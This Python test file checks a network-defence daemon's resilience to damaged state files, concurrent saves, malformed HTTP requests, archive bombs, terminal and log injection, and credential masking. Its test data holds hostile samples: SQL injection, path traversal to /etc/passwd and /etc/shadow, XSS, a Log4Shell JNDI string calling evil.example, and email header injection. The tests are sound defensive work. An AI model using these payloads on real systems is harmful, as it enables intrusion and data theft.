"""Things that must not stop or crash the daemon: a damaged state file, two saves at the same moment,
numbers that do not fit the database, half a line left in a sample file by a crash."""

import gzip
import json
import os
import threading

import pytest

from port_authority import fsutil
from port_authority.cli import _render_status as render_status
from port_authority.engine.model import PayloadModel
from port_authority.engine.train import load_jsonl
from port_authority.feedback import FeedbackStore
from port_authority.fsutil import atomic_write, atomic_write_json, load_state, need, remove_stale_tmp

from . import test_automode
from .test_automode import call

daemon = test_automode.daemon  # the fixture: a daemon on a temporary state directory, with .remake()


pytestmark = pytest.mark.damaged_state


# ----------------------------------------------------------------------------- writing
def test_many_threads_saving_the_same_file_all_succeed(tmp_path):
    path = str(tmp_path / "state.json")
    errors = []

    def save(n):
        try:
            for i in range(60):
                atomic_write_json(path, {"writer": n, "i": i, "pad": "x" * 2000})
        except Exception as exc:  # the old shared "state.json.tmp" made one of two renames fail here
            errors.append(exc)
    threads = [threading.Thread(target=save, args=(n,)) for n in range(8)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    assert errors == []
    assert set(json.load(open(path))) == {"writer", "i", "pad"}        # one complete version
    assert os.listdir(tmp_path) == ["state.json"]                      # no temporary file left
    assert os.stat(path).st_mode & 0o777 == 0o600


def test_failed_save_leaves_the_old_file_and_no_litter(tmp_path):
    path = str(tmp_path / "state.json")
    atomic_write_json(path, {"v": 1})
    with pytest.raises(TypeError):
        atomic_write_json(path, {"v": object()})
    assert json.load(open(path)) == {"v": 1} and os.listdir(tmp_path) == ["state.json"]


def test_stale_temporary_files_are_removed_at_start(tmp_path):
    (tmp_path / "lists.json.123.456.0.tmp").write_text("{")
    (tmp_path / "notes.tmp").write_text("an admin's own file")
    (tmp_path / "lists.json").write_text("{}")
    assert remove_stale_tmp(str(tmp_path)) == 1
    assert sorted(os.listdir(tmp_path)) == ["lists.json", "notes.tmp"]


# ----------------------------------------------------------------------------- reading
@pytest.mark.parametrize("content", [b"", b'{"a": [1, 2', b"\x00\xff\xfe{{{", b"null", b"[]", b'"x"', b"7"])
def test_damaged_file_is_set_aside_not_raised(tmp_path, content):
    path = tmp_path / "thing.json"
    path.write_bytes(content)
    assert load_state(str(path), "thing") is None
    assert not path.exists() and (tmp_path / "thing.json.damaged").read_bytes() == content
    (prob,) = fsutil.state_problems()
    assert prob["what"] == "thing" and prob["kept_as"].endswith(".damaged") and not prob["recovered"]


def test_missing_file_is_not_a_problem_and_shape_checks_count(tmp_path):
    assert load_state(str(tmp_path / "none.json"), "x") is None and fsutil.state_problems() == []
    path = tmp_path / "s.json"
    path.write_text('{"rules": 5}')
    assert load_state(str(path), "rules", lambda d: need(d["rules"], list, "rules")) is None
    assert "rules: unexpected int" in fsutil.state_problems()[0]["reason"]
    gz = tmp_path / "b.json.gz"
    gz.write_bytes(gzip.compress(b'{"ok": 1}'))
    assert load_state(str(gz), "baseline", gz=True) == {"ok": 1}
    gz.write_bytes(gzip.compress(b'{"ok": 1}')[:-6])
    assert load_state(str(gz), "baseline", gz=True) is None


def test_backup_is_used_when_the_file_is_damaged(tmp_path):
    path = str(tmp_path / "lists.json")
    atomic_write_json(path, {"v": 1}, backup=True)
    atomic_write_json(path, {"v": 2}, backup=True)
    assert json.load(open(path + ".bak")) == {"v": 1}
    atomic_write(path, "", backup=False)                         # what a full disk or a crash leaves behind
    assert load_state(path, "lists", backup=True) == {"v": 1}
    (prob,) = fsutil.state_problems()
    assert prob["recovered"] is True
    os.unlink(path + ".bak")
    atomic_write(path, "{")
    assert load_state(path, "lists", backup=True) is None


# ----------------------------------------------------------------------------- the daemon as a whole
def _fill(daemon):
    assert call(daemon, 0, "allow.add", network="192.0.2.1")["ok"]
    assert call(daemon, 0, "deny.add", network="198.51.100.0/24")["ok"]
    assert call(daemon, 0, "mode.set", mode="selective")["ok"]
    assert call(daemon, 0, "patch.add", pattern="evil-thing-[0-9]+", sample="GET /evil-thing-42 HTTP/1.1")["ok"]
    assert call(daemon, 0, "llm.pause")["ok"]
    state = daemon.cfg.general.state_dir
    daemon.shutdown()
    return state


def _state_files(state):
    return sorted(f for f in os.listdir(state)
                  if os.path.isfile(os.path.join(state, f)) and f.endswith((".json", ".json.gz")))


@pytest.mark.parametrize("content", [b"", b'{"half": [', b"\xff\xfe\x00", b"null", b"[]", b'{"patches": 5, "ledger": 3, '
                                     b'"active": 1, "tokens": 2, "rules": {}, "mode": 9, "today": [], "allow": 7}'])
def test_daemon_starts_when_every_state_file_is_damaged(daemon, content):
    state = _fill(daemon)
    names = _state_files(state)
    assert {"lists.json", "runtime.json", "virtual_patches.json"} <= set(names)
    for name in os.listdir(state):
        if name.endswith(".bak"):
            os.unlink(os.path.join(state, name))                 # worst case: no previous version either
    for name in names:
        with open(os.path.join(state, name), "wb") as fh:
            fh.write(gzip.compress(content) if name.endswith(".gz") and content[:1] in (b"n", b"[", b"{") else content)
    d = daemon.remake()                                          # must not raise
    try:
        st = call(d, 0, "status")
        assert st["ok"] and st["result"]["mode"] == "monitor"    # back to config.toml's mode
        damaged = {p["what"] for p in st["result"]["state_problems"]}
        assert {"allow/deny/ban lists", "runtime settings (mode)", "virtual patches"} <= damaged
        assert "!! STATE    allow/deny/ban lists: the saved file was damaged, started without it" in render_status(st["result"])
        for cmd in ("allow.list", "ban.list", "patch.list", "autonomy.status", "llm.status", "llm.usage", "incidents.list",
                    "suppress.list", "feedback.status", "playbook.pending", "crs.status", "rules.status", "model.status"):
            assert call(d, 0, cmd)["ok"], cmd
        assert call(d, 0, "allow.add", network="192.0.2.2")["ok"]   # and it can save again
    finally:
        d.shutdown()
    assert os.path.exists(os.path.join(state, "lists.json.damaged"))


def test_lists_and_mode_come_back_from_the_previous_version(daemon):
    state = _fill(daemon)
    for name in ("lists.json", "runtime.json"):
        assert os.path.exists(os.path.join(state, name + ".bak")), name
        open(os.path.join(state, name), "w").close()             # empty: a power cut at the wrong moment
    d = daemon.remake()
    try:
        allowed = [e["network"] for e in call(d, 0, "allow.list")["result"]]
        assert "192.0.2.1/32" in allowed                         # the deny entry was the change being saved
        problems = call(d, 0, "status")["result"]["state_problems"]
        assert problems and all(p["recovered"] for p in problems)
        assert "used the previous version" in render_status(call(d, 0, "status")["result"])
    finally:
        d.shutdown()


def test_promoted_model_is_used_after_a_restart_and_a_damaged_one_is_not_fatal(daemon):
    """The learner is created after the first pipeline: the promoted model used to be dropped at every
    restart (until the next config reload)."""
    state = daemon.cfg.general.state_dir
    bundled_bias = daemon.pipeline.model.bias
    promoted = PayloadModel.load()
    promoted.bias = bundled_bias + 0.123
    promoted.save(os.path.join(state, "model.json.gz"))
    daemon.shutdown()
    d = daemon.remake()
    assert d.pipeline.model.bias == pytest.approx(bundled_bias + 0.123)
    d.shutdown()
    with open(os.path.join(state, "model.json.gz"), "wb") as fh:
        fh.write(b"\x1f\x8b not a model")
    d = daemon.remake()
    try:
        assert d.pipeline.model.bias == pytest.approx(bundled_bias)
        assert [p["what"] for p in fsutil.state_problems()] == ["retrained detection model"]
    finally:
        d.shutdown()


def test_numbers_that_do_not_fit_the_database_are_a_clean_error(daemon):
    for cmd, args in (("events.list", {"min_score": 2 ** 63}), ("incidents.get", {"id": 2 ** 70}),
                      ("events.get", {"id": -2 ** 64}), ("events.list", {"limit": float("inf")})):
        r = call(daemon, 0, cmd, **args)
        assert not r["ok"] and "internal error" not in r["error"], (cmd, r)


def test_rule_set_commands_can_run_at_the_same_time(daemon):
    errors = []

    def work(n):
        for i in range(40):
            for cmd, args in (("crs.disable", {"rule_id": 942100 + (i % 5)}), ("crs.enable", {"rule_id": 942100 + (i % 5)}),
                              ("crs.clear", {}), ("rules.clear", {}), ("rules.disable", {"sid": 2000000 + i}),
                              ("mode.set", {"mode": ("monitor", "selective")[i % 2]})):
                r = call(daemon, 0, cmd, **args)
                if not r["ok"] and "internal error" in r["error"]:
                    errors.append((cmd, r["error"]))
    threads = [threading.Thread(target=work, args=(n,)) for n in range(6)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    assert errors == []
    state = daemon.cfg.general.state_dir
    assert [f for f in os.listdir(state) if f.endswith(".tmp")] == []
    assert json.load(open(os.path.join(state, "runtime.json")))["mode"] in ("monitor", "selective")


# ----------------------------------------------------------------------------- sample file (JSON lines)
def test_half_a_line_in_the_sample_file_is_skipped_and_not_glued_to_the_next(tmp_path):
    fb = FeedbackStore(str(tmp_path))
    fb.add_sample("GET /a", 0, source="admin")
    with open(fb.samples_path, "a") as fh:
        fh.write('{"text": "GET /cut-off-by-a-cra')                # no newline: the process died here
    fb.add_sample("GET /b", 1, source="admin")
    with open(fb.samples_path, "a") as fh:
        fh.write("null\n[1]\n")
    assert load_jsonl(fb.samples_path) == [("GET /a", 0), ("GET /b", 1)]
    assert fb.sample_counts()["benign"] == 1 and fb.sample_counts()["malicious"] == 1
    assert fb.pending_samples() == []
    with open(fb.samples_path, "a") as fh:
        fh.write('{"text": "x", "label": 7}\n')
    with pytest.raises(ValueError, match="label must be 0 or 1"):   # a real mistake in a training file still is one
        load_jsonl(fb.samples_path)


# ----------------------------------------------------------------------------- HTTP listeners
import http.client  # noqa: E402
import shutil  # noqa: E402
import socket  # noqa: E402
import ssl  # noqa: E402
import subprocess  # noqa: E402
import time  # noqa: E402
import urllib.error  # noqa: E402
import urllib.request  # noqa: E402
from http.server import BaseHTTPRequestHandler  # noqa: E402

from port_authority.httpserver import BadRequest, GuardedHTTPServer, body_length, read_body, tls_context  # noqa: E402


class _Echo(BaseHTTPRequestHandler):
    def _answer(self, code, body):
        self.send_response(code)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):  # noqa: N802
        self._answer(200, b"ok")

    def do_POST(self):  # noqa: N802
        try:
            self._answer(200, read_body(self, 1000))
        except BadRequest as exc:
            self._answer(exc.status, str(exc).encode())

    def log_message(self, *args):
        pass


def _serve(**kw):
    srv = GuardedHTTPServer(("127.0.0.1", 0), _Echo, **kw)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv, srv.server_address[1]


def _raw(port, data, timeout=5.0):
    with socket.create_connection(("127.0.0.1", port), timeout=timeout) as s:
        s.sendall(data)
        out = b""
        while True:
            chunk = s.recv(65536)
            if not chunk:
                return out
            out += chunk


def test_content_length_must_be_a_sane_number():
    for raw in ("-1", "abc", "1e3", "٣", "9" * 13, " "):
        with pytest.raises(BadRequest):
            body_length({"Content-Length": raw}, 1000)
    with pytest.raises(BadRequest) as too_big:
        body_length({"Content-Length": "1001"}, 1000)
    assert too_big.value.status == 413
    assert body_length({}, 1000) == 0 and body_length({"Content-Length": " 12 "}, 1000) == 12
    srv, port = _serve(timeout=3.0)
    try:
        t0 = time.time()
        for bad in (b"-1", b"abc"):   # "-1" used to mean: read until the client hangs up
            out = _raw(port, b"POST / HTTP/1.0\r\nContent-Length: " + bad + b"\r\n\r\nxx")
            assert out.startswith(b"HTTP/1.0 400"), out[:40]
        assert _raw(port, b"POST / HTTP/1.0\r\nContent-Length: 5000\r\n\r\n").startswith(b"HTTP/1.0 413")
        assert _raw(port, b"POST / HTTP/1.0\r\nContent-Length: 2\r\n\r\nhi").endswith(b"hi")
        assert time.time() - t0 < 2.5
    finally:
        srv.shutdown()
        srv.server_close()


def test_silent_clients_are_dropped_and_capped():
    srv, port = _serve(timeout=2.0, max_connections=50, max_per_client=5)
    silent = [socket.create_connection(("127.0.0.1", port)) for _ in range(12)]
    try:
        deadline, most = time.time() + 1.8, 0
        while srv.status()["refused"] < 7 and time.time() < deadline:
            most = max(most, srv.status()["connections"])
            time.sleep(0.02)
        most = max(most, srv.status()["connections"])
        assert most == 5 and srv.status()["refused"] == 7                           # one client cannot take every slot
        deadline = time.time() + 6
        while srv.status()["connections"] and time.time() < deadline:
            time.sleep(0.1)
        assert srv.status()["connections"] == 0                                     # the timeout freed them
        assert urllib.request.urlopen(f"http://127.0.0.1:{port}/", timeout=5).read() == b"ok"
    finally:
        for s in silent:
            s.close()
        srv.shutdown()
        srv.server_close()


@pytest.mark.skipif(not shutil.which("openssl"), reason="openssl is needed to make a test certificate")
def test_a_client_that_never_starts_tls_does_not_block_the_listener(tmp_path):
    """With TLS around the listening socket the handshake ran inside accept(): one idle connection stopped
    the dashboard, the fleet listener and the hub for everybody."""
    cert, key = str(tmp_path / "c.pem"), str(tmp_path / "k.pem")
    subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-keyout", key, "-out", cert,
                    "-days", "2", "-subj", "/CN=localhost"], check=True, capture_output=True)
    srv, port = _serve(tls=tls_context(cert, key), timeout=3.0)
    ctx = ssl.create_default_context()
    ctx.check_hostname, ctx.verify_mode = False, ssl.CERT_NONE
    idle = socket.create_connection(("127.0.0.1", port))        # connected, says nothing
    try:
        time.sleep(0.2)
        t0 = time.time()
        assert urllib.request.urlopen(f"https://127.0.0.1:{port}/", timeout=5, context=ctx).read() == b"ok"
        assert time.time() - t0 < 2
        with pytest.raises((urllib.error.URLError, ConnectionError, http.client.HTTPException)):
            urllib.request.urlopen(f"http://127.0.0.1:{port}/", timeout=5)   # plain HTTP to the TLS port: no hang
        assert urllib.request.urlopen(f"https://127.0.0.1:{port}/", timeout=5, context=ctx).read() == b"ok"
    finally:
        idle.close()
        srv.shutdown()
        srv.server_close()


def test_hub_answers_malformed_json_with_400(tmp_path):
    from port_authority.hub import HubServer, HubState
    state = HubState(str(tmp_path / "hub"))
    server = HubServer(state, "127.0.0.1:0", ui_token="ui-secret-token")
    server.start()
    try:
        port = server.port
        for body in (b"[]", b'"x"', b"null", b"7", b"{nope"):
            out = _raw(port, b"POST /v1/enroll HTTP/1.0\r\nContent-Length: %d\r\n\r\n%s" % (len(body), body))
            assert out.startswith(b"HTTP/1.0 400"), (body, out[:40])
        out = _raw(port, b"POST /v1/enroll HTTP/1.0\r\nContent-Length: -1\r\n\r\n")
        assert out.startswith(b"HTTP/1.0 400")
        token = state.create_token()
        state.enroll(token, "edge-1")
        for payload in ({"status": "up"}, {"events": [1, None]}, {"reports": "x"}, {"events": {"a": 1}}):
            with pytest.raises(ValueError, match="malformed heartbeat"):
                state.heartbeat("edge-1", payload)
        assert state.nodes["edge-1"]["last_seen"] is None      # nothing was half applied
        assert state.heartbeat("edge-1", {"status": {"mode": "enforce"}, "events": [{"src_ip": "203.0.113.5"}]})
    finally:
        server.stop()


# ----------------------------------------------------------------------------- event database and secrets file
@pytest.mark.parametrize("damage", ["garbage", "truncated", "directory"])
def test_damaged_event_database_is_set_aside(daemon, damage):
    state = _fill(daemon)
    db = os.path.join(state, "events.db")
    if damage == "garbage":
        with open(db, "wb") as fh:
            fh.write(b"\x00not a database" * 300)
    elif damage == "truncated":
        data = open(db, "rb").read()
        with open(db, "wb") as fh:
            fh.write(data[:3000])
    else:
        for suffix in ("", "-wal", "-shm"):
            if os.path.exists(db + suffix):
                os.unlink(db + suffix)
        os.mkdir(db)
    d = daemon.remake()
    try:
        assert call(d, 0, "events.list")["ok"] and call(d, 0, "audit.list")["ok"]
        d.store.add_event(ts=2.0, sensor="weblog", src_ip="203.0.113.10", proto="tcp", score=90, action="flagged",
                          reasons=["x"], excerpt="x")
        assert len(call(d, 0, "events.list")["result"]) == 1
        assert "event database" in {p["what"] for p in fsutil.state_problems()}
        assert os.path.exists(db + ".damaged")
        allowed = [e["network"] for e in call(d, 0, "allow.list")["result"]]
        assert "192.0.2.1/32" in allowed                        # everything else is still there
    finally:
        d.shutdown()


def test_unreadable_secrets_file_is_said_plainly_and_does_not_open_doors(daemon, tmp_path):
    from port_authority import secrets
    path = daemon.secrets_path
    for content in (b"\x00\xff not toml [[[", b"[api_keys\nanthropic = "):
        with open(path, "wb") as fh:
            fh.write(content)
        os.chmod(path, 0o600)
        st = call(daemon, 0, "status")
        assert st["ok"]                                          # status itself still works
        assert "!! SECRETS" in render_status(st["result"]) and "cannot be read as TOML" in render_status(st["result"])
        r = call(daemon, 0, "llm.set_key", provider="anthropic", key="sk-ant-" + "x" * 40)
        assert not r["ok"] and "cannot be read as TOML" in r["error"] and "internal error" not in r["error"]
        assert open(path, "rb").read() == content                # not overwritten: other secrets may be in there
        assert secrets.get_secret("integrations", "proxy_key", path) is None
        with pytest.raises(secrets.SecretsError):                # ... but for a key that guards a door:
            secrets.get_secret("integrations", "proxy_key", path, strict=True)
        assert "cannot be read as TOML" in secrets.permission_warnings(path)[0]
    os.unlink(path)
    assert call(daemon, 0, "status")["result"]["state_problems"] == []
    assert secrets.get_secret("integrations", "proxy_key", path, strict=True) is None   # no file = no key set


def test_proxy_hook_refuses_everything_when_its_key_cannot_be_read(tmp_path):
    """No key configured means the hook is open to the local web server. An unreadable secrets file is not
    "no key": it used to be treated that way."""
    from port_authority import secrets
    from port_authority.config import Config, ProxyConfig
    from port_authority.engine.pipeline import Pipeline
    from port_authority.lists import ListManager
    from port_authority.proxyhook import ProxyHook
    path = str(tmp_path / "secrets.toml")
    cfg = Config()
    cfg.engine.custom_rules_dir = ""
    lists = ListManager()
    hook = ProxyHook(lambda: ProxyConfig(enabled=True, listen="127.0.0.1:0", challenges=False),
                     pipeline_getter=lambda: Pipeline.build(cfg, lists), lists=lists, mode_getter=lambda: "enforce",
                     key_getter=lambda: secrets.get_secret("integrations", "proxy_key", path, strict=True),
                     state_dir=str(tmp_path))
    hook.start()

    def status(key=None):
        req = urllib.request.Request(f"http://127.0.0.1:{hook.port}/v1/check", headers={
            "X-Original-URI": "/", "X-Real-IP": "198.51.100.7", **({"X-PA-Key": key} if key else {})})
        try:
            return urllib.request.urlopen(req, timeout=5).status
        except urllib.error.HTTPError as exc:
            return exc.code
    try:
        assert status() == 200                                   # no secrets file: no key, open as documented
        secrets.set_secret("integrations", "proxy_key", "k" * 40, path)
        assert status() == 403 and status("k" * 40) == 200
        with open(path, "wb") as fh:
            fh.write(b"\xff\xfe broken")
        assert status() == 403 and status("k" * 40) == 403       # nobody gets in until the file is fixed
    finally:
        hook.stop()


# ----------------------------------------------------------------------------- attacker text in front of people
def test_control_characters_never_reach_the_terminal(capsys, monkeypatch):
    from port_authority import cli, textsafe
    hostile = "GET /\x1b[2J\x1b]0;owned\x07 HTTP/1.1 ‮gnp.exe \x9b31m\r\x00 ok\ttab\nnext"
    shown = textsafe.visible(hostile)
    assert "\x1b" not in shown and "\x07" not in shown and "‮" not in shown and "\x9b" not in shown and "\r" not in shown
    assert "\\x1b[2J" in shown and "\\u202e" in shown and "\ttab\nnext" in shown        # written out, layout kept
    assert textsafe.one_line("a\r\nBcc: x\x1b") == "a  Bcc: x " and textsafe.plain("a\nb\x00") == "a\nb "
    assert textsafe.slack("<!channel> & <http://evil|click>") == "&lt;!channel&gt; &amp; &lt;http://evil|click&gt;"

    def fake(args):
        print(hostile)
        print("to stderr " + hostile, file=cli.sys.stderr)
        return 0
    monkeypatch.setattr(cli, "cmd_doctor", fake)
    before = (cli.sys.stdout, cli.sys.stderr)
    assert cli.main(["doctor"]) == 0
    out, err = capsys.readouterr()
    assert "\x1b" not in out + err and "\\x1b[2J" in out and "\\x1b[2J" in err
    assert (cli.sys.stdout, cli.sys.stderr) == before                                   # put back afterwards
    assert cli.main(["--json", "doctor"]) == 0                                          # machine output is not rewritten
    assert "\x1b[2J" in capsys.readouterr().out


def test_log_lines_cannot_be_forged_by_text_in_an_event():
    import logging

    from port_authority.daemon import OneLineFormatter
    fmt = OneLineFormatter("%(levelname)s %(name)s: %(message)s")
    rec = logging.LogRecord("port_authority", logging.WARNING, "", 0, "blocked %s from %s",
                            ("GET /x\nWARNING port_authority: mode changed to monitor by root\x1b[2K", "203.0.113.9"), None)
    line = fmt.format(rec)
    assert "\n" not in line and "\x1b" not in line and "\\nWARNING port_authority: mode changed" in line
    try:
        raise RuntimeError("boom")
    except RuntimeError:
        import sys
        rec = logging.LogRecord("port_authority", logging.ERROR, "", 0, "failed", None, sys.exc_info())
    assert "Traceback" in fmt.format(rec) and "\n" in fmt.format(rec)                   # tracebacks keep their lines


def test_alerts_with_hostile_text_are_sent_and_cannot_stop_alerting(tmp_path):
    from port_authority.alerts import AlertDispatcher
    from port_authority.config import AlertChannelConfig, AlertsConfig
    posts, mails = [], []

    class SMTP:
        def __init__(self, *a, **k):
            pass

        def __enter__(self):
            return self

        def __exit__(self, *a):
            return False

        def send_message(self, msg):
            mails.append(msg)
    cfg = AlertsConfig(enabled=True, channels=[
        AlertChannelConfig(name="s", type="slack", url="https://hooks.example/s"),
        AlertChannelConfig(name="d", type="discord", url="https://hooks.example/d"),
        AlertChannelConfig(name="n", type="ntfy", topic="t"),
        AlertChannelConfig(name="m", type="email", smtp_host="localhost", mail_from="pa@example.com",
                           mail_to=["ops@example.com"], starttls=False)])
    d = AlertDispatcher(cfg, str(tmp_path / "secrets.toml"), smtp_factory=SMTP, hostname="web-1",
                        post=lambda url, body, headers, timeout: posts.append((url, body, headers)))
    alert = {"kind": "runtime", "score": 95, "title": "runtime: evil\r\nBcc: attacker@example.com\x1b[2J",
             "body": "process: <!channel> <http://evil.example|click here> @everyone\x00\nline two"}
    res = d.deliver(alert)
    assert res == {"s": "ok", "d": "ok", "n": "ok", "m": "ok"}, res                      # the mail used to raise ValueError
    slack_text = json.loads(posts[0][1])["text"]
    assert "<!channel>" not in slack_text and "&lt;!channel&gt;" in slack_text and "<http" not in slack_text
    discord = json.loads(posts[1][1])
    assert discord["allowed_mentions"] == {"parse": []}
    assert "\n" not in posts[2][2]["Title"] and "\r" not in posts[2][2]["Title"]
    subject = mails[0]["Subject"]
    assert "\n" not in subject and "\r" not in subject and "Bcc: attacker" in subject and mails[0]["Bcc"] is None
    assert "\x00" not in mails[0].get_content() and "line two" in mails[0].get_content()
    # whatever goes wrong inside one delivery, the next alert still goes out
    calls = []
    real = d._send

    def flaky(ch, a):
        calls.append(ch.name)
        if a["title"] == "bad":
            raise ValueError("something nobody thought of")
        return real(ch, a)
    d._send = flaky
    assert all(v.startswith("error: ValueError") for v in d.deliver({"kind": "x", "title": "bad", "body": ""}).values())
    d._handle({"kind": "x", "title": "bad", "body": ""})
    assert d.deliver({"kind": "x", "title": "good", "body": ""})["s"] == "ok"


def test_other_peoples_credentials_are_masked_in_stored_events_and_attacks_are_not(tmp_path):
    from port_authority.bus import EventBus
    from port_authority.store import EventStore
    from port_authority.textsafe import redact_credentials as r
    request = ("GET /account HTTP/1.1\nHost: shop.example\nAuthorization: Bearer abcDEF123456789.tokenvalue-xyz\n"
               "Cookie: session=0123456789abcdef0123456789abcdef; theme=dark; csrftoken=ZZZZZZZZZZZZZZZZZZZZ\n"
               "X-Api-Key: 9f8e7d6c5b4a39281706\n\nuser=alice&password=CorrectHorse9&remember=1")
    masked = r(request)
    for secret in ("abcDEF123456789", "0123456789abcdef0123456789abcdef", "ZZZZZZZZZZ", "9f8e7d6c5b4a", "CorrectHorse9"):
        assert secret not in masked
    assert "theme=dark" in masked and "user=alice" in masked and "\n\nuser=alice" in masked      # the rest is as it was
    assert r('{"password": "hunter2hunter2", "token": "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.abcdefghij"}') == \
        '{"password": "[REDACTED]", "token": "[REDACTED-JWT]"}'
    assert "4111" not in r("GET /pay?card=4111 1111 1111 1111&amount=10 HTTP/1.1")
    assert "SECRET" not in r("key sk-ant-SECRETAAAA1111222233334444555566667777 and AKIAABCDEFGHIJKLMNOP")
    # attacks sit in the same places and must stay readable
    for attack in ("POST /login HTTP/1.1\n\nuser=admin&password=' OR '1'='1",
                   "GET / HTTP/1.1\nAuthorization: Bearer ${jndi:ldap://evil.example/a}\n"
                   "Cookie: x=${jndi:ldap://e/a}; id=1' OR 1=1--",
                   "GET /wp-login.php?pwd=../../etc/passwd HTTP/1.1", "GET /?token=..%2f..%2fetc%2fpasswd",
                   "GET /?password=%27%20OR%201=1", "GET /?session=<script>alert(1)</script>",
                   "Authorization: Bearer ../../../../etc/shadow", "GET /?id=1' UNION SELECT password FROM users-- HTTP/1.1",
                   "GET /api/v1/users/12345678901234567890 HTTP/1.1"):
        assert r(attack) == attack, attack
    # in the store: what is kept, published to exports and alerts, and shown to viewers is the masked text
    bus, seen = EventBus(), []
    bus.subscribe("event", lambda t, ev: seen.append(ev))
    store = EventStore(str(tmp_path / "events.db"), bus=bus)
    store.add_event(ts=1.0, sensor="weblog", src_ip="203.0.113.5", score=90, action="flagged", reasons=["x"], excerpt=request)
    assert store.list_events()[0]["excerpt"] == masked == seen[0]["excerpt"]
    assert b"CorrectHorse9" not in open(tmp_path / "events.db", "rb").read()
    store.redact = False                                                                         # general.redact_events = false
    store.add_event(ts=2.0, sensor="weblog", src_ip="203.0.113.6", score=90, action="flagged", reasons=["x"], excerpt=request)
    assert "CorrectHorse9" in store.list_events()[0]["excerpt"]
    store.close()


def test_an_imported_rule_archive_cannot_unpack_without_limit(monkeypatch):
    """Rule sets are read into memory by the process that guards the network. A small archive that claims
    to hold gigabytes must be refused, not unpacked."""
    import io
    import tarfile
    import zipfile
    from port_authority import crs
    from port_authority.suricata import iter_rule_lines

    def tar(members):
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w:gz") as tf:
            for name, size in members:
                info = tarfile.TarInfo(name)
                info.size = size
                tf.addfile(info, io.BytesIO(b"#" * size))
        return buf.getvalue()

    ok = tar([("crs/rules/REQUEST-901.conf", 1000), ("crs/rules/x.data", 10)])
    files, datas = crs.CrsRuleSet.read_source(ok, "crs.tar.gz")
    assert list(files) == ["REQUEST-901.conf"] and "x.data" in datas
    monkeypatch.setattr(crs, "MAX_UNPACKED_FILE", 5000)
    monkeypatch.setattr(crs, "MAX_UNPACKED", 12000)
    with pytest.raises(ValueError, match="not a rule file"):
        crs.CrsRuleSet.read_source(tar([("crs/rules/big.conf", 6000)]), "crs.tar.gz")
    with pytest.raises(ValueError, match="not a rule set"):
        crs.CrsRuleSet.read_source(tar([(f"crs/rules/r{i}.conf", 4000) for i in range(4)]), "crs.tar.gz")
    zbuf = io.BytesIO()
    with zipfile.ZipFile(zbuf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("crs/rules/bomb.conf", b"#" * 6000)
    with pytest.raises(ValueError, match="not a rule file"):
        crs.CrsRuleSet.read_source(zbuf.getvalue(), "crs.zip")
    assert len(list(iter_rule_lines(tar([("rules/a.rules", 100)]), "et.tar.gz"))) == 1


def test_two_savers_at_once_leave_no_spare_names_behind(tmp_path):
    """The backup is a second name for the current file, renamed onto <file>.bak. When two threads make that name
    for the same current file, the second rename is one of a file onto itself, which does nothing and leaves the
    name there: one stray file per collision, each holding an old copy of the state."""
    import os
    import threading

    from port_authority import fsutil
    path = str(tmp_path / "lists.json")
    fsutil.atomic_write(path, b"0", backup=True)
    # the collision itself, without needing luck: a second name for the current file already is the backup
    os.link(path, path + ".bak.new")
    os.replace(path + ".bak.new", path + fsutil.BAK_SUFFIX)
    fsutil.atomic_write(path, b"1", backup=True)
    assert sorted(os.listdir(tmp_path)) == ["lists.json", "lists.json.bak"]
    # and with real threads
    def save(n):
        for i in range(200):
            fsutil.atomic_write(path, f"{n}-{i}".encode(), backup=True)
    threads = [threading.Thread(target=save, args=(n,)) for n in range(4)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    assert sorted(os.listdir(tmp_path)) == ["lists.json", "lists.json.bak"]
